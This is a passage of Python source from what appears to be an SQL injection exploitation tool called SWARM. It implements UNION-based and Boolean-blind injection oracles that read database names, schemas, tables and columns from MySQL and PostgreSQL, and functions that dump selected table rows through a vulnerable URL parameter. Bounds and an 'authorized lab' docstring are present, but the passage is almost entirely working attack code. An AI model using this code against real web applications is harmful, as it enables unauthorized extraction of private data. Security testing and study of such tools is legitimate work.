        extracted_values = []
        for attempt in (1, 2):
            observation = request(_make_url(url, parameter, value))
            report(value, repetition + attempt - 1, observation)
            extracted = _mysql_metadata_value(observation, marker, value)
            if extracted is None:
                raise ValueError(f"MySQL {label} metadata was not returned; result is inconclusive.")
            extracted_values.append(extracted)
        if extracted_values[0] != extracted_values[1]:
            raise ValueError(f"MySQL {label} metadata was not repeatable; result is inconclusive.")
        return extracted_values[0]

    # Listing schemas/databases does not depend on DATABASE(). The operator
    # selects a schema from this list before asking SWARM for its tables.
    if database_name is None and (include_tables or table_name is not None):
        if boolean_mode:
            database_hex = extract_boolean_scalar("HEX(DATABASE())", 128)
            try:
                database_name = bytes.fromhex(database_hex).decode("utf-8")
            except (ValueError, UnicodeDecodeError) as exc:
                raise ValueError("Current database could not be decoded from Boolean metadata.") from exc
        else:
            database_expression = "CONCAT('SWARM_DATABASE_BEGIN:',HEX(DATABASE()),':SWARM_DATABASE_END')"
            database_value = _mysql_metadata_union_value(
                selected, context, database_expression, union_columns,
                quote_style=quote_style, expression_index=result_column,
            )
            database_observations = []
            for attempt in (1, 2):
                observation = request(_make_url(url, parameter, database_value))
                report(database_value, attempt, observation)
                database_observations.append(_mysql_database_result_value(observation, database_value))
            if database_observations[0] is None or database_observations[0] != database_observations[1]:
                raise ValueError("Current database could not be validated from repeatable query output.")
            database_name = database_observations[0]
    database_name = database_name or ""
    if database_name and (
        len(database_name.encode("utf-8")) > 64 or any(ord(c) < 32 for c in database_name)
    ):
        raise ValueError("Current database identifier is invalid or unavailable.")

    database_hex = database_name.encode("utf-8").hex()
    schemas_expr = (
        "CONCAT('SWARM_SCHEMAS:',COALESCE((SELECT GROUP_CONCAT(HEX(schema_name) "
        "ORDER BY schema_name SEPARATOR 0x2c) FROM (SELECT schema_name "
        "FROM information_schema.schemata ORDER BY schema_name LIMIT 50) "
        "AS swarm_schema_rows),''))"
    )
    tables_expr = (
        "CONCAT('SWARM_TABLES:',COALESCE((SELECT GROUP_CONCAT(HEX(table_name) "
        "ORDER BY table_name SEPARATOR 0x2c) FROM (SELECT table_name "
        f"FROM information_schema.tables WHERE table_schema=0x{database_hex} "
        "ORDER BY table_name LIMIT 100) AS swarm_table_rows),''))"
    )
    schemas = _decode_mysql_hex_list(
        run_query("schema", "SWARM_SCHEMAS:", schemas_expr, 1), 50
    ) if include_schemas else ()
    if include_tables and not database_name:
        raise ValueError("Select a database before enumerating its tables.")
    tables = _decode_mysql_hex_list(
        run_query("table", "SWARM_TABLES:", tables_expr, 3), 100
    ) if include_tables else ()

    columns: tuple[tuple[str, str], ...] = ()
    if table_name is not None:
        table_hex = table_name.encode("utf-8").hex()
        columns_expr = (
            "CONCAT('SWARM_COLUMNS:',COALESCE((SELECT GROUP_CONCAT("
            "HEX(CONCAT(column_name,0x3a,column_type)) ORDER BY ordinal_position "
            "SEPARATOR 0x2c) FROM (SELECT column_name,column_type,ordinal_position "
            "FROM information_schema.columns "
            f"WHERE table_schema=0x{database_hex} AND table_name=0x{table_hex} "
            "ORDER BY ordinal_position LIMIT 100) AS swarm_column_rows),''))"
        )
        columns_raw = run_query("column", "SWARM_COLUMNS:", columns_expr, 5)
        columns = tuple(
            (name[:128], data_type[:128])
            for item in _decode_mysql_hex_list(columns_raw, 100)
            for name, separator, data_type in [item.partition(":")]
            if separator and name and data_type
        )

    return MySQLMetadataResult(
        database_name=database_name, schemas=schemas, tables=tables, columns=columns,
        extraction_mode="boolean" if boolean_mode else "union",
        evidence=(
            {"source": "pg_catalog.pg_namespace", "limit": 50},
            {"source": "pg_catalog.pg_tables", "database": database_name, "limit": 100},
            *(
                ({"source": "information_schema.columns", "database": database_name,
                  "table": table_name, "limit": 100},)
                if table_name is not None else ()
            ),
        ),
    )


def _mysql_boolean_scalar_extractor(
    url: str, parameter: str, selected: str, context: SqlParameterContext,
    request: Callable[[str], ScannerObservation],
    report: Callable[[str, int, ScannerObservation], None],
    baseline: ScannerObservation, true_suffix: str | None, false_suffix: str | None,
    *, request_budget: int,
) -> Callable[[str, int], str]:
    """Build a repeatable MySQL Boolean oracle for one bounded scalar extraction."""
    if not isinstance(true_suffix, str) or not isinstance(false_suffix, str):
        raise ValueError("Boolean extraction syntax is missing.")
    allowed = {(yes, no) for _name, yes, no in _boolean_pairs(context, "mysql")}
    if (true_suffix, false_suffix) not in allowed:
        raise ValueError("Boolean extraction syntax does not match the assessed predicate pair.")
    literal = next((value for value in ("'1'='1", '"1"="1', "CAST(1 AS SIGNED)=1", "(SELECT 1)=1", "1=1") if value in true_suffix), None)
    if literal is None:
        raise ValueError("Verified Boolean syntax cannot accept scalar predicates.")
    control_hashes = []
    unknown_response_details: list[str] = []
    requests_used = 0
    for suffix in (true_suffix, true_suffix, false_suffix, false_suffix):
        candidate = selected + suffix
        observation = request(_make_url(url, parameter, candidate))
        requests_used += 1
        report(candidate, requests_used, observation)
        if observation.status_code != baseline.status_code or _body_has_sql_error(
            observation.body.decode("utf-8", errors="replace")
        ):
            raise ValueError("Boolean response classes failed fresh worker-side verification.")
        control_hashes.append(_digest(observation, selected, candidate))
    if (
        control_hashes[0] != control_hashes[1]
        or control_hashes[2] != control_hashes[3]
        or control_hashes[0] == control_hashes[2]
    ):
        raise ValueError("Boolean response classes failed fresh worker-side verification.")
    true_hash = control_hashes[0]
    false_hash = control_hashes[2]

    def predicate_result(predicate: str) -> bool | None:
        nonlocal requests_used
        if requests_used >= request_budget:
            raise ValueError("Boolean dump request budget exhausted.")
        suffix = true_suffix.replace(literal, f"({predicate})", 1) + "-- "
        candidate = selected + suffix
        observation = request(_make_url(url, parameter, candidate))
        requests_used += 1
        report(candidate, requests_used, observation)
        body_text = observation.body.decode("utf-8", errors="replace")
        digest = _digest(observation, selected, candidate)
        if observation.status_code != baseline.status_code or _body_has_sql_error(body_text):
            reason = "database-error response" if _body_has_sql_error(body_text) else "status changed"
            unknown_response_details.append(
                f"{reason}: HTTP {observation.status_code}, {observation.response_bytes} B, sha256 {digest[:12]}"
            )
            return None
        if digest == true_hash:
            return True
        if digest == false_hash:
            return False
        unknown_response_details.append(
            f"unclassified response: HTTP {observation.status_code}, "
            f"{observation.response_bytes} B, sha256 {digest[:12]}"
        )
        return None

    def twice(predicate: str) -> bool:
        first, second = predicate_result(predicate), predicate_result(predicate)
        if first is None or second is None:
            raise ValueError(
                "Boolean dump predicate produced a response outside both verified "
                "TRUE/FALSE classes. SWARM will not guess the predicate result. "
                + ("Last response: " + unknown_response_details[-1] if unknown_response_details else "")
            )
        if first != second:
            raise ValueError(
                "Boolean dump predicate returned conflicting TRUE/FALSE classes on repetition."
            )
        return first

    def extract(expression: str, max_length: int) -> str:
        low, high = 0, max_length
        while low < high:
            middle = (low + high) // 2
            if twice(f"LENGTH(COALESCE(({expression}),''))>{middle}"):
                low = middle + 1
            else:
                high = middle
        if low == max_length and twice(f"LENGTH(COALESCE(({expression}),''))>{max_length}"):
            raise ValueError("Boolean dump row exceeded the encoded-length limit.")
        chars = []
        for position in range(1, low + 1):
            char_expr = f"ASCII(SUBSTRING(COALESCE(({expression}),''),{position},1))"
            lo, hi = 48, 102
            while lo < hi:
                middle = (lo + hi) // 2
                if twice(f"({char_expr})>{middle}"):
                    lo = middle + 1
                else:
                    hi = middle
            if chr(lo) not in "0123456789ABCDEFabcdef:NV":
                raise ValueError("Boolean dump returned a character outside the verified dump alphabet.")
            chars.append(chr(lo))
        return "".join(chars)

    return extract


def _generic_boolean_scalar_extractor(
    url: str, parameter: str, selected: str, context: SqlParameterContext,
    request: Callable[[str], ScannerObservation],
    report: Callable[..., None],
    baseline: ScannerObservation, true_suffix: str, false_suffix: str,
    *, request_budget: int = 1200,
) -> tuple[Callable[[str], bool], Callable[..., str]]:
    """Create a dialect-agnostic Boolean oracle and bounded scalar reader."""
    from swarm.engines.sql.dbms import get_boolean_predicate_profiles

    allowed = {(yes, no) for _name, yes, no in _boolean_pairs(context, None)}
    for profile in get_boolean_predicate_profiles():
        allowed.update(
            (yes, no) for _name, yes, no in _boolean_pairs(context, profile.key)
        )
    if (true_suffix, false_suffix) not in allowed:
        raise ValueError("Persisted Boolean syntax is not a registered dialect predicate pair.")
    literal = next((value for value in ("'1'='1", '"1"="1', "1=1") if value in true_suffix), None)

    def build_predicate_suffix(predicate: str) -> str:
        if literal is not None:
            return true_suffix.replace(literal, f"({predicate})", 1)
        true_left, _, true_right = true_suffix.rpartition("=")
        false_left, _, false_right = false_suffix.rpartition("=")
        if true_left == false_left and true_right == "1" and false_right == "2":
            operator = re.match(r"(?is)^(.*\b(?:AND|OR)\s+)", true_left)
            if operator is not None:
                return operator.group(1) + f"({predicate})"
        raise ValueError("Persisted Boolean syntax cannot accept generic scalar predicates.")
    true_hash = _digest(baseline, selected, selected)
    control_hashes = []
    control_observations: list[tuple[str, int, ScannerObservation, str]] = []
    used = 0
    for suffix in (true_suffix, true_suffix, false_suffix, false_suffix):
        candidate = selected + suffix
        observed = request(_make_url(url, parameter, candidate))
        used += 1
        if observed.status_code != baseline.status_code or _body_has_sql_error(
            observed.body.decode("utf-8", errors="replace")
        ):
            report(candidate, used, observed, "UNKNOWN_CLASS", phase="oracle_revalidation")
            raise ValueError(
                "Stored Boolean oracle revalidation failed: a control request was rejected "
                "or returned a SQL error; metadata extraction was not started."
            )
        control_digest = _digest(observed, selected, candidate)
        control_hashes.append(control_digest)
        control_observations.append((candidate, used, observed, control_digest))

    true_controls_match = (
        control_hashes[0] == true_hash and control_hashes[1] == true_hash
    )
    false_controls_repeat = control_hashes[2] == control_hashes[3]
    false_is_distinct = control_hashes[2] != true_hash
    if not (true_controls_match and false_controls_repeat and false_is_distinct):
        # Do not promote an unclassified or unstable response to a FALSE oracle.
        # Emit telemetry before aborting so the operator can see why revalidation
        # failed. No scalar/catalog predicate is sent after this gate.
        for candidate, repetition, observed, digest in control_observations:
            oracle_class = "TRUE_CLASS" if digest == true_hash else "UNKNOWN_CLASS"
            report(candidate, repetition, observed, oracle_class, phase="oracle_revalidation")
        raise ValueError(
            "Stored Boolean oracle revalidation failed: TRUE controls must match the "
            "fresh baseline, and repeated FALSE controls must match each other while "
            "remaining distinct from TRUE. Metadata extraction was not started."
        )

    false_hash = control_hashes[2]
    # Classify the false controls only after their repeated response establishes
    # a stable class distinct from the fresh baseline.
    for candidate, repetition, observed, digest in control_observations:
        report(
            candidate, repetition, observed,
            "TRUE_CLASS" if digest == true_hash else "FALSE_CLASS",
            phase="oracle_revalidation",
        )

    def predicate_once(predicate: str, phase: str) -> bool:
        nonlocal used
        if used >= request_budget:
            raise ValueError("Boolean metadata request budget exhausted.")
        candidate = selected + build_predicate_suffix(predicate) + "-- "
        observed = request(_make_url(url, parameter, candidate))
        used += 1
        if observed.status_code != baseline.status_code or _body_has_sql_error(
            observed.body.decode("utf-8", errors="replace")
        ):
            report(candidate, used, observed, "UNKNOWN_CLASS", phase=phase)
            raise ValueError("Boolean scalar predicate was rejected by the DBMS.")
        digest = _digest(observed, selected, candidate)
        oracle_class = (
            "TRUE_CLASS" if digest == true_hash
            else "FALSE_CLASS" if digest == false_hash
            else "UNKNOWN_CLASS"
        )
        report(candidate, used, observed, oracle_class, phase=phase)
        if oracle_class == "UNKNOWN_CLASS":
            raise ValueError("Boolean scalar predicate returned an unknown response class.")
        return oracle_class == "TRUE_CLASS"

    def predicate_twice(predicate: str) -> bool:
        first = predicate_once(predicate, "result_verification")
        second = predicate_once(predicate, "result_verification")
        if first != second:
            raise ValueError("Boolean scalar predicate was not repeatable.")
        return first

    def extract(
        expression: str, max_length: int, length_function: str,
        substring_function: str, *, character_alphabet: str | None = None,
        verify_printable_range: bool = True, coalesce_expression: bool = True,
    ) -> str:
        if length_function not in {"LENGTH", "LEN"} or substring_function not in {"SUBSTRING", "SUBSTR"}:
            raise ValueError("Unsupported Boolean metadata dialect functions.")
        if not isinstance(verify_printable_range, bool) or not isinstance(coalesce_expression, bool):
            raise ValueError("Boolean scalar verification options are invalid.")
        if character_alphabet is not None:
            if (not isinstance(character_alphabet, str) or not 2 <= len(character_alphabet) <= 64
                    or len(set(character_alphabet)) != len(character_alphabet)
                    or not character_alphabet.isascii()
                    or any(ord(char) < 32 or ord(char) > 126 for char in character_alphabet)):
                raise ValueError("Boolean scalar character alphabet is invalid.")
            alphabet = "".join(sorted(character_alphabet))
        else:
            alphabet = None
        length_value = f"COALESCE(({expression}),'')" if coalesce_expression else f"({expression})"
        length_expr = f"{length_function}({length_value})"
        low, high = 0, max_length
        while low < high:
            middle = (low + high) // 2
            if predicate_once(f"{length_expr}>{middle}", "scalar_extraction"):
                low = middle + 1
            else:
                high = middle
        if low == max_length and predicate_once(
            f"{length_expr}>{max_length}", "scalar_extraction"
        ):
            raise ValueError("Boolean metadata scalar exceeded its length bound.")
        output = []
        for position in range(1, low + 1):
            char_expr = f"ASCII({substring_function}(({expression}),{position},1))"
            if alphabet is None:
                lo, hi = 32, 126
                while lo < hi:
                    middle = (lo + hi) // 2
                    if predicate_once(f"{char_expr}>{middle}", "scalar_extraction"):
                        lo = middle + 1
                    else:
                        hi = middle
                if verify_printable_range:
                    invalid_predicate = f"({char_expr}<32 OR {char_expr}>126)"
                    compact_invalid = f"({char_expr} NOT BETWEEN 32 AND 126)"
                    try:
                        candidate = selected + build_predicate_suffix(invalid_predicate) + "-- "
                        use_legacy = len(candidate.encode("utf-8")) <= 512
                    except ValueError:
                        use_legacy = False
                    if predicate_once(
                        invalid_predicate if use_legacy else compact_invalid,
                        "scalar_extraction",
                    ):
                        raise ValueError("Boolean metadata contained unsupported non-printable characters.")
            else:
                # Catalog list expressions use a three-digit hexadecimal character
                # length followed by a UTF-8 hex name. The alphabet contains
                # only 16 symbols, requiring four binary-search predicates. The caller verifies the complete scalar
                # against the database, so a separate membership request per
                # character is redundant and only increases request volume.
                lo, hi = 0, len(alphabet) - 1
                while lo < hi:
                    middle = (lo + hi) // 2
                    if predicate_once(f"{char_expr}>{ord(alphabet[middle])}", "scalar_extraction"):
                        lo = middle + 1
                    else:
                        hi = middle
                output.append(alphabet[lo])
                continue
            output.append(chr(lo))
        return "".join(output)

    return predicate_twice, extract


def enumerate_boolean_current_database(
    url: str, parameter: str, request: Callable[[str], ScannerObservation], *,
    baseline: ScannerObservation, boolean_true_suffix: str, boolean_false_suffix: str,
    probe_callback: Callable[[dict], None] | None = None,
    request_budget: int = MAX_BOOLEAN_METADATA_REQUESTS,
) -> MySQLMetadataResult:
    """Identify a supported DBMS profile using Boolean predicates and recover its current database name."""
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((value for name, value in pairs if name == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)

    def report(
        value: str, repetition: int, observation: ScannerObservation,
        oracle_class: str = "UNKNOWN_CLASS", *, phase: str = "probe",
    ) -> None:
        if probe_callback is not None:
            outcome, failure_reason, _has_error = _probe_characteristics(observation, value)
            probe_callback({
                "phase": phase, "technique": "enumeration", "repetition": repetition,
                "status": observation.status_code, "duration_ms": observation.duration_ms,
                "response_bytes": observation.response_bytes, "outcome": outcome,
                "failure_reason": failure_reason[:240],
                "oracle_class": oracle_class,
            })

    if (isinstance(request_budget, bool) or not isinstance(request_budget, int)
            or not 8 <= request_budget <= MAX_BOOLEAN_METADATA_REQUESTS):
        raise ValueError("Boolean metadata request budget is outside the supported bound.")
    from swarm.engines.sql.dbms import get_boolean_metadata_profiles

    requests_used = [0]

    def bounded_request(candidate_url: str) -> ScannerObservation:
        if requests_used[0] >= request_budget:
            raise ValueError("Boolean metadata request budget exhausted.")
        requests_used[0] += 1
        return request(candidate_url)

    for profile in get_boolean_metadata_profiles():
        remaining_budget = request_budget - requests_used[0]
        if remaining_budget < 8:
            break
        predicate, extract = _generic_boolean_scalar_extractor(
            url, parameter, selected, context, bounded_request, report, baseline,
            boolean_true_suffix, boolean_false_suffix,
            request_budget=remaining_budget,
        )
        expression = profile.database_expression
        length_function = profile.length_function
        substring_function = profile.substring_function
        try:
            length_expr = f"{length_function}(COALESCE(({expression}),''))"
            if not predicate(f"{length_expr}>=0") or predicate(f"{length_expr}<0"):
                continue
            database_name = extract(
                expression, profile.max_database_name_bytes,
                length_function, substring_function,
            )
            escaped_database = database_name.replace("'", "''")
            if not predicate(f"COALESCE(({expression}),'') = '{escaped_database}'"):
                continue
            if (not database_name
                    or len(database_name.encode("utf-8")) > profile.max_database_name_bytes):
                continue
            if any(ord(char) < 32 for char in database_name):
                continue
            return MySQLMetadataResult(
                database_name=database_name, schemas=(database_name,), tables=(),
                columns=(), evidence=(
                    {"source": "current-database scalar", "dbms_profile": profile.key},
                ), extraction_mode=f"boolean-{profile.key}",
            )
        except ValueError:
            continue
    if requests_used[0] >= request_budget:
        raise ValueError("Boolean metadata request budget exhausted before DBMS identification completed.")
    raise ValueError(
        "Boolean SQLi is confirmed, but no registered DBMS current-database expression passed repeatable Boolean verification."
    )



def enumerate_postgresql_metadata(
    url: str, parameter: str, request: Callable[[str], ScannerObservation], *,
    operation: str, baseline: ScannerObservation,
    boolean_true_suffix: str, boolean_false_suffix: str,
    database_name: str = "", schema_name: str = "", table_name: str = "",
    probe_callback: Callable[[dict], None] | None = None,
    request_budget: int = MAX_POSTGRESQL_CATALOG_REQUESTS,
) -> SqlMetadataResult:
    """Enumerate bounded PostgreSQL catalogs through the verified Boolean oracle.

    PostgreSQL catalogs are database-local. Database names can be listed from
    pg_database, but schemas/tables/columns are available only for the database
    to which the vulnerable application is currently connected.
    """
    from swarm.engines.sql.adapters.postgresql import POSTGRESQL_ADAPTER

    if operation not in {"databases", "schemas", "tables", "columns"}:
        raise ValueError("Unsupported PostgreSQL catalog operation.")
    if (isinstance(request_budget, bool) or not isinstance(request_budget, int)
            or not 8 <= request_budget <= MAX_POSTGRESQL_CATALOG_REQUESTS):
        raise ValueError("PostgreSQL catalog request budget is outside the supported bound.")
    for label, value in (("database", database_name), ("schema", schema_name), ("table", table_name)):
        if not isinstance(value, str) or len(value.encode("utf-8")) > 63:
            raise ValueError(f"Selected PostgreSQL {label} name is invalid.")
        if any(ord(char) < 0x20 or ord(char) == 0x7f for char in value):
            raise ValueError(f"Selected PostgreSQL {label} name contains a control character.")
    if operation in {"schemas", "tables", "columns"} and not database_name:
        raise ValueError("Select a PostgreSQL database before catalog enumeration.")
    if operation in {"tables", "columns"} and not schema_name:
        raise ValueError("Select a PostgreSQL schema before table enumeration.")
    if operation == "columns" and not table_name:
        raise ValueError("Select a PostgreSQL table before column enumeration.")

    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((value for name, value in pairs if name == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    requests_used = [0]

    def bounded_request(candidate_url: str) -> ScannerObservation:
        if requests_used[0] >= request_budget:
            raise ValueError("PostgreSQL catalog request budget exhausted.")
        requests_used[0] += 1
        return request(candidate_url)

    def report(value: str, repetition: int, observation: ScannerObservation,
               oracle_class: str = "UNKNOWN_CLASS", *, phase: str = "probe") -> None:
        if probe_callback is None:
            return
        outcome, failure_reason, _has_error = _probe_characteristics(observation, value)
        probe_callback({
            "phase": phase, "technique": "enumeration",
            "repetition": repetition, "status": observation.status_code,
            "duration_ms": observation.duration_ms,
            "response_bytes": observation.response_bytes,
            "outcome": outcome, "failure_reason": failure_reason[:240],
            "oracle_class": oracle_class,
        })

    remaining = request_budget - requests_used[0]
    if remaining < 8:
        raise ValueError("PostgreSQL catalog request budget exhausted.")
    predicate, scalar = _generic_boolean_scalar_extractor(
        url, parameter, selected, context, bounded_request, report,
        baseline, boolean_true_suffix, boolean_false_suffix,
        request_budget=remaining,
    )

    def extract_repeatable(expression: str) -> str:
        # PostgreSQL database/schema/table list expressions return a
        # concatenation of three-digit character lengths and lowercase hex names.
        # The length prefixes make the stream unambiguous without delimiters,
        # reducing the extraction alphabet to 16 symbols (four predicates
        # per character) while preserving full-value verification.
        # Column metadata includes type names, so it keeps the general
        # printable-ASCII extractor. Both paths verify the complete recovered
        # scalar below, making a per-character printable-range probe redundant.
        character_alphabet = (
            "0123456789abcdef" if operation in {"databases", "schemas", "tables"}
            else None
        )
        first = scalar(
            expression, 200, "LENGTH", "SUBSTRING",
            character_alphabet=character_alphabet,
            verify_printable_range=False,
            coalesce_expression=(operation == "columns"),
        )
        escaped = first.replace("'", "''")
        if not predicate(f"COALESCE(({expression}),'') = '{escaped}'"):
            raise ValueError("PostgreSQL catalog result failed repeatable value verification.")
        return first

    current_database = ""
    if operation != "databases":
        current_database_matches = predicate(
            f"current_database() = {POSTGRESQL_ADAPTER.quote_literal(database_name)}"
        )
        if not current_database_matches:
            raise ValueError(
                "Selected database is not the application's current PostgreSQL database; "
                "PostgreSQL cannot enumerate another database's schemas over this connection."
            )
        current_database = database_name

    if operation == "databases":
        raw = extract_repeatable(POSTGRESQL_ADAPTER.database_list_expression(10))
        databases = tuple(sorted(POSTGRESQL_ADAPTER.decode_length_prefixed_hex_list(raw, 10)))
        return SqlMetadataResult(
            database_name="", schemas=databases, tables=(), columns=(),
            extraction_mode="boolean-postgresql",
            evidence=({"source": "pg_catalog.pg_database", "limit": 10,
                       "oracle": "repeatable_boolean"},),
        )
    if operation == "schemas":
        raw = extract_repeatable(POSTGRESQL_ADAPTER.schema_list_expression(20))
        schemas = tuple(sorted(POSTGRESQL_ADAPTER.decode_length_prefixed_hex_list(raw, 20)))
        return SqlMetadataResult(
            database_name=current_database, schemas=schemas, tables=(), columns=(),
            extraction_mode="boolean-postgresql",
            evidence=({"source": "information_schema.schemata", "limit": 20,
                       "oracle": "repeatable_boolean"},),
        )
    if operation == "tables":
        raw = extract_repeatable(POSTGRESQL_ADAPTER.table_list_expression(schema_name, 25))
        tables = tuple(sorted(POSTGRESQL_ADAPTER.decode_length_prefixed_hex_list(raw, 25)))
        return SqlMetadataResult(
            database_name=current_database, schemas=(), tables=tables, columns=(),
            extraction_mode="boolean-postgresql",
            evidence=({"source": "information_schema.tables", "schema": schema_name,
                       "limit": 25, "oracle": "repeatable_boolean"},),
        )
    raw = extract_repeatable(
        POSTGRESQL_ADAPTER.column_list_expression(schema_name, table_name, 30)
    )
    columns = POSTGRESQL_ADAPTER.decode_column_list(raw, 30)
    return SqlMetadataResult(
        database_name=current_database, schemas=(), tables=(), columns=columns,
        extraction_mode="boolean-postgresql",
        evidence=({"source": "information_schema.columns", "schema": schema_name,
                   "table": table_name, "limit": 30, "oracle": "repeatable_boolean"},),
    )

def dump_mysql_table_data(
    url: str, parameter: str, request: Callable[[str], ScannerObservation], *,
    database_name: str, table_name: str, columns: tuple[str, ...],
    union_columns: int | None = None, union_quote_style: str | None = None,
    boolean_true_suffix: str | None = None, boolean_false_suffix: str | None = None,
    baseline: ScannerObservation | None = None, max_rows: int = 50,
    payload_callback: Callable[[str, str, int, int], None] | None = None,
    probe_callback: Callable[[dict], None] | None = None,
) -> tuple[tuple[str, ...], ...]:
    """Retrieve a bounded sample from explicitly selected columns in an authorized lab."""
    if not database_name or len(database_name.encode("utf-8")) > 64 or any(ord(c) < 32 for c in database_name):
        raise ValueError("Invalid selected database.")
    if not table_name or len(table_name.encode("utf-8")) > 64:
        raise ValueError("Invalid selected table.")
    if not isinstance(columns, tuple) or not 1 <= len(columns) <= MAX_SELECTED_DUMP_COLUMNS:
        raise ValueError(
            f"Select between one and {MAX_SELECTED_DUMP_COLUMNS} columns; the Explorer exposes at most "
            f"{MAX_SELECTED_DUMP_COLUMNS} columns per table."
        )
    if any(not isinstance(name, str) or not name or len(name.encode("utf-8")) > 64 for name in columns):
        raise ValueError("Invalid selected column.")
    if not isinstance(max_rows, int) or isinstance(max_rows, bool) or not 1 <= max_rows <= 50:
        raise ValueError("Dump row limit must be between 1 and 50.")
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((value for name, value in pairs if name == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    def report(value: str, repetition: int, observation: ScannerObservation) -> None:
        if payload_callback is not None:
            payload_callback("dump", value, repetition, observation.status_code)
        if probe_callback is not None:
            outcome, failure_reason, _has_error = _probe_characteristics(observation, value)
            probe_callback({
                "phase": "probe",
                "technique": "dump",
                "repetition": repetition,
                "status": observation.status_code,
                "duration_ms": observation.duration_ms,
                "response_bytes": observation.response_bytes,
                "outcome": outcome,
                "failure_reason": failure_reason[:240],
            })

    quote_style = union_quote_style or _mysql_default_quote_style(context)
    boolean_mode = union_columns is None and bool(boolean_true_suffix and boolean_false_suffix)
    if union_columns is not None:
        visible_columns = _verify_mysql_union_columns(
            url, parameter, selected, context, union_columns, request, report,
            quote_style=quote_style,
        )
    elif not boolean_mode:
        shape = _discover_mysql_union_shape(
            selected, context,
            lambda value: request(_make_url(url, parameter, value)),
            report,
        )
        if shape is None:
            raise ValueError("No repeatable UNION query result was verified.")
        union_columns, visible_columns, quote_style = shape
    else:
        visible_columns = ()
    if not boolean_mode and (
        not isinstance(union_columns, int) or isinstance(union_columns, bool)
        or not 1 <= union_columns <= MAX_UNION_COLUMNS
    ):
        raise ValueError("No repeatable UNION query result was verified.")
    if not boolean_mode and not visible_columns:
        raise ValueError("No rendered UNION result column was verified.")
    result_column = visible_columns[0] if visible_columns else 0

    def ident(name: str) -> str:
        return chr(96) + name.replace(chr(96), chr(96) * 2) + chr(96)

    # Encode each field independently: row separators can occur in data, and
    # arbitrary binary fields must not be forced through UTF-8 decoding.
    selected_parts = [
        f"IF({ident(name)} IS NULL,'N',CONCAT('V',HEX(CAST({ident(name)} AS BINARY))))"
        for name in columns
    ]
    selected_expr = "CONCAT(" + ",':',".join(selected_parts) + ")"
    table_ref = f"{ident(database_name)}.{ident(table_name)}"
    if boolean_mode:
        if baseline is None:
            raise ValueError("Boolean-blind data extraction requires a fresh response baseline.")
        extractor = _mysql_boolean_scalar_extractor(
            url, parameter, selected, context, request, report,
            baseline, boolean_true_suffix, boolean_false_suffix,
            request_budget=32000,
        )
        # Boolean extraction is slower than UNION. Bound it to ten rows and
        # 256 hex characters per row (127 decoded bytes plus a row marker).
        rows = []
        for offset in range(min(max_rows, 10)):
            row_value = "CONCAT('1'," + selected_expr + ")"
            expression = (
                f"COALESCE((SELECT {row_value} FROM {table_ref} "
                f"LIMIT {offset},1),'0')"
            )
            encoded = extractor(expression, max_length=256)
            if encoded == "0":
                break
            if not encoded.startswith("1"):
                raise ValueError("Boolean dump returned malformed row data.")
            rows.append(_decode_mysql_dump_fields(encoded[1:], len(columns)))
        return tuple(rows)
    rows = []
    for offset in range(max_rows):
        expression = (
            "CONCAT('SWARM_DUMP_BEGIN:',COALESCE((SELECT "
            f"{selected_expr} FROM {table_ref} "
            f"LIMIT {offset},1),'NO_ROW'),':SWARM_DUMP_END')"
        )
        value = _mysql_metadata_union_value(
            selected, context, expression, union_columns,
            quote_style=quote_style, expression_index=result_column,
        )
        repeated_rows = []
        for repetition in (1, 2):
            observation = request(_make_url(url, parameter, value))
            report(value, offset * 2 + repetition, observation)
            encoded = _mysql_dump_result_value(observation, value)
            if encoded is None:
                from html import unescape
                diagnostic_body = unescape(
                    observation.body.decode("utf-8", errors="replace")
                )
                diagnostic_body = re.sub(r"<[^>]*>", "", diagnostic_body)
                diagnostic_body = _strip_reflected_value(diagnostic_body, value)
                diagnostic_body = re.sub(r"\s+", "", diagnostic_body)
                start_markers = len(re.findall(r"SWARM_DUMP_BEGIN", diagnostic_body, re.I))
                end_markers = len(re.findall(r"SWARM_DUMP_END", diagnostic_body, re.I))
                sql_error = _body_has_sql_error(
                    observation.body.decode("utf-8", errors="replace")
                )
                raise ValueError(
                    "Selected data marker was not recovered: "
                    f"HTTP {observation.status_code}, {observation.response_bytes} bytes, "
                    f"start markers={start_markers}, end markers={end_markers}, "
                    f"database error text={'yes' if sql_error else 'no'}. "
                    "No data was accepted from an unverified response."
                )
            if encoded == "NO_ROW":
                repeated_rows.append(None)
                continue
            repeated_rows.append(_decode_mysql_dump_fields(encoded, len(columns)))
        if repeated_rows[0] != repeated_rows[1]:
            raise ValueError("Dump result was not repeatable; extraction is inconclusive.")
        if repeated_rows[0] is None:
            break
        rows.append(repeated_rows[0])
    return tuple(rows)



def dump_postgresql_table_data(
    url: str, parameter: str, request: Callable[[str], ScannerObservation], *,
    schema_name: str, table_name: str, columns: tuple[str, ...],
    boolean_true_suffix: str, boolean_false_suffix: str,
    baseline: ScannerObservation, max_rows: int = 5,
    probe_callback: Callable[[dict], None] | None = None,
) -> tuple[tuple[str, ...], ...]:
    """Extract a small, explicitly selected PostgreSQL row sample via a verified Boolean oracle."""
    from swarm.engines.sql.adapters.postgresql import POSTGRESQL_ADAPTER

    if not isinstance(columns, tuple) or not 1 <= len(columns) <= 8:
        raise ValueError("PostgreSQL dump supports one to eight explicitly selected columns per operation.")
    if len(set(columns)) != len(columns):
        raise ValueError("PostgreSQL dump column selection contains duplicates.")
    if not 1 <= max_rows <= 5:
        raise ValueError("PostgreSQL dump row limit must be between one and five.")
    # Validate every identifier before building any SQL expression.
    POSTGRESQL_ADAPTER.quote_identifier(schema_name)
    POSTGRESQL_ADAPTER.quote_identifier(table_name)
    for column in columns:
        POSTGRESQL_ADAPTER.quote_identifier(column)

    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((value for name, value in pairs if name == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    budget = 7000
    used = [0]

    def bounded_request(candidate_url: str) -> ScannerObservation:
        if used[0] >= budget:
